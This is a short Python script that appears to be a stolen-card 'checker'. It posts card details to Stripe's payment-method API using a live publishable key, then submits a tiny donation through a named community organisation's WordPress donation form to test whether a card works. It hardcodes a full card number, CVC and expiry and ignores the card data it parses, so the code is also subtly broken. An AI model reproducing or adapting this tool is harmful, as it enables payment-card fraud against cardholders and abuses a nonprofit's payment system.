import requests,re
import random
def Tele(ccx):
	ccx=ccx.strip()
	n = ccx.split("|")[0]
	mm = ccx.split("|")[1]
	yy = ccx.split("|")[2]
	cvc = ccx.split("|")[3]
	if "20" in yy:#Mo3gza
		yy = yy.split("20")[1]
	r = requests.session()
	
	random_amount1 = random.randint(1, 4)
	random_amount2 = random.randint(1, 99)

	headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-site',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
	}
	
	data = 'type=card&billing_details[name]=Sakura&card[number]=4430450046660469&card[cvc]=564&card[exp_month]=05&card[exp_year]=27&guid=NA&muid=NA&sid=NA&payment_user_agent=stripe.js%2F83a1f53796%3B+stripe-js-v3%2F83a1f53796%3B+card-element&key=pk_live_51LqLrcKuYyCGsqVmBqB3jxUQeCs9GCzZG82Y0qXBJdE6WyvpXeKTBGpJ0xv0ObkWN98nTCwHInf77IpJv5Ka1ZEk00zcyPxtd9'
	
	response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
	
	pm = response.json()['id']
	
	headers = {
	    'authority': 'mauritaniancommunity-dmv-usa.org',
	    'accept': 'application/json, text/javascript, */*; q=0.01',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
	    'origin': 'https://mauritaniancommunity-dmv-usa.org',
	    'referer': 'https://mauritaniancommunity-dmv-usa.org/membership-donations/',
	    'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
	    'x-requested-with': 'XMLHttpRequest',
	}
	
	data = {
	    'action': 'wp_full_stripe_inline_donation_charge',
	    'wpfs-form-name': 'Dmv',
	    'wpfs-form-get-parameters': '%7B%7D',
	    'wpfs-custom-amount': 'other',
	    'wpfs-custom-amount-unique': '0.3',
	    'wpfs-donation-frequency': 'one-time',
	    'wpfs-card-holder-email': 'barlarlar10@oemails.com',
	    'wpfs-card-holder-name': 'Sakura',
	    'wpfs-stripe-payment-method-id': f'{pm}',
	}
	
	response = requests.post(
	    'https://mauritaniancommunity-dmv-usa.org/wp-admin/admin-ajax.php',
	    headers=headers,
	    data=data,
	)
	
	return response.text